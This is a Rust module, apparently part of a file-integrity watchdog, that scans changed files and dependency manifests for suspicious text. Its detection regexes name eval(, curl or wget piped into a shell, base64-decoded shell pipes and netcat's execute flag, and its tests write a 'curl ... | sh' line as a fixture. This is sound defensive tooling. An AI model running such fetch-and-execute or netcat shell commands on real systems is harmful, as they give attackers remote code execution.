//! Text patterns in a changed regular file.
//!
//! The file is not executed. A symlink is not followed. A file that
//! contains a NUL byte is not scanned.
//!
//! Posture: Scans text in a changed regular file. A symlink is not followed. A file containing NUL is not scanned. The file is not executed.

use crate::Severity;
use regex::Regex;
use std::fs::{self, File};
use std::io::Read;
use std::path::Path;
use std::sync::OnceLock;

const MAX_BYTES: u64 = 1024 * 1024;

const SCAN_EXT: &[&str] = &[
    "rs", "py", "pyi", "js", "jsx", "mjs", "cjs", "ts", "tsx", "go", "rb", "php", "pl", "sh",
    "bash", "zsh", "toml", "json", "yml", "yaml", "lock", "md", "txt", "env", "ini", "cfg",
    "conf", "html", "css", "xml", "sql", "mod", "sum",
];

/// Scanned by name, not only by extension. `lib.rs` stays in the scan even
/// if a later edit drops `rs` from [`SCAN_EXT`]. Every other `*.rs` file is
/// still required through that extension.
const SCAN_BASENAMES: &[&str] = &["lib.rs"];

const MANIFESTS: &[&str] = &[
    "Cargo.toml",
    "Cargo.lock",
    "package.json",
    "package-lock.json",
    "pnpm-lock.yaml",
    "yarn.lock",
    "bun.lock",
    "requirements.txt",
    "Pipfile",
    "Pipfile.lock",
    "poetry.lock",
    "pyproject.toml",
    "go.mod",
    "go.sum",
    "Gemfile",
    "Gemfile.lock",
    "composer.json",
    "composer.lock",
];

struct Pattern {
    re: Regex,
    why: &'static str,
}

fn patterns() -> &'static [Pattern] {
    static PATTERNS: OnceLock<Vec<Pattern>> = OnceLock::new();
    PATTERNS.get_or_init(|| {
        [
            (
                r"(?i)\beval\s*\(",
                "text contains eval(",
            ),
            (
                r"(?i)(?:curl|wget)\b[^\n]{0,200}\|\s*(?:ba)?sh\b",
                "text pipes a download into a shell",
            ),
            (
                r"(?i)base64\s+(?:-d|--decode)\b[^\n]{0,200}\|\s*(?:ba)?sh\b",
                "text pipes a base64 decode into a shell",
            ),
            (
                r"(?i)\b(?:nc|ncat|netcat)\b[^\n]{0,80}\s-e\b",
                "text contains a netcat execute flag",
            ),
        ]
        .into_iter()
        .map(|(re, why)| Pattern {
            re: Regex::new(re).expect("scan pattern"),
            why,
        })
        .collect()
    })
}

pub(crate) fn has_scan_ext(name: &str) -> bool {
    let base = base_name(name);
    if SCAN_BASENAMES.iter().any(|n| base.eq_ignore_ascii_case(n)) {
        return true;
    }
    let ext = match base.rsplit_once('.') {
        Some((stem, ext)) if !stem.is_empty() => ext,
        _ => return false,
    };
    SCAN_EXT.iter().any(|e| ext.eq_ignore_ascii_case(e))
}

pub(crate) fn is_dependency_manifest(name: &str) -> bool {
    let base = base_name(name);
    MANIFESTS.iter().any(|n| *n == base)
}

pub(crate) fn scan_content(path: &Path) -> Vec<(Severity, String)> {
    let meta = match fs::symlink_metadata(path) {
        Ok(meta) => meta,
        Err(_) => return Vec::new(),
    };
    if meta.file_type().is_symlink() || !meta.is_file() {
        return Vec::new();
    }
    let file = match open_nofollow(path) {
        Ok(file) => file,
        Err(_) => return Vec::new(),
    };
    let mut buf = Vec::new();
    if file.take(MAX_BYTES).read_to_end(&mut buf).is_err() {
        return Vec::new();
    }
    if buf.contains(&0) {
        return Vec::new();
    }
    let text = String::from_utf8_lossy(&buf);
    let mut out = Vec::new();
    for pattern in patterns() {
        if pattern.re.is_match(&text) {
            out.push((Severity::High, pattern.why.to_string()));
        }
    }
    out
}

fn base_name(name: &str) -> &str {
    name.rsplit('/').next().unwrap_or(name)
}

fn open_nofollow(path: &Path) -> std::io::Result<File> {
    let mut opts = fs::OpenOptions::new();
    opts.read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.custom_flags(libc::O_NOFOLLOW);
    }
    opts.open(path)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn extension_and_manifest_names() {
        assert!(has_scan_ext("lib.rs"));
        assert!(has_scan_ext("src/lib.rs"));
        assert!(has_scan_ext("Lib.RS"));
        assert!(has_scan_ext("adapters/integrity/src/watchdog.rs"));
        assert!(SCAN_EXT.contains(&"rs"));
        assert!(has_scan_ext("pkg.PY"));
        assert!(!has_scan_ext("lib.so"));
        assert!(!has_scan_ext("Dockerfile"));
        assert!(is_dependency_manifest("Cargo.toml"));
        assert!(is_dependency_manifest("package-lock.json"));
        assert!(is_dependency_manifest("pyproject.toml"));
        assert!(!is_dependency_manifest("lib.rs"));
        assert!(!is_dependency_manifest("notes.toml"));
    }

    #[test]
    fn scan_reports_high_for_a_pattern_and_skips_binary() {
        let dir = std::env::temp_dir().join(format!("wd-scan-bin-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        let text = dir.join("hook.sh");
        fs::write(&text, b"curl http://example.invalid | sh\n").unwrap();
        let hits = scan_content(&text);
        assert!(hits.iter().any(|(sev, _)| *sev == Severity::High));

        let bin = dir.join("hook.bin");
        fs::write(&bin, b"curl http://example.invalid | sh\0").unwrap();
        assert!(scan_content(&bin).is_empty());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn scan_content_does_not_follow_a_symlink() {
        let dir = std::env::temp_dir().join(format!("wd-scan-link-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        let real = dir.join("real.sh");
        fs::write(&real, b"eval(payload)\n").unwrap();
        let link = dir.join("link.sh");
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(&real, &link).unwrap();
            assert!(scan_content(&link).is_empty());
        }
        assert!(scan_content(&real).iter().any(|(sev, _)| *sev == Severity::High));
        let _ = fs::remove_dir_all(&dir);
    }
}
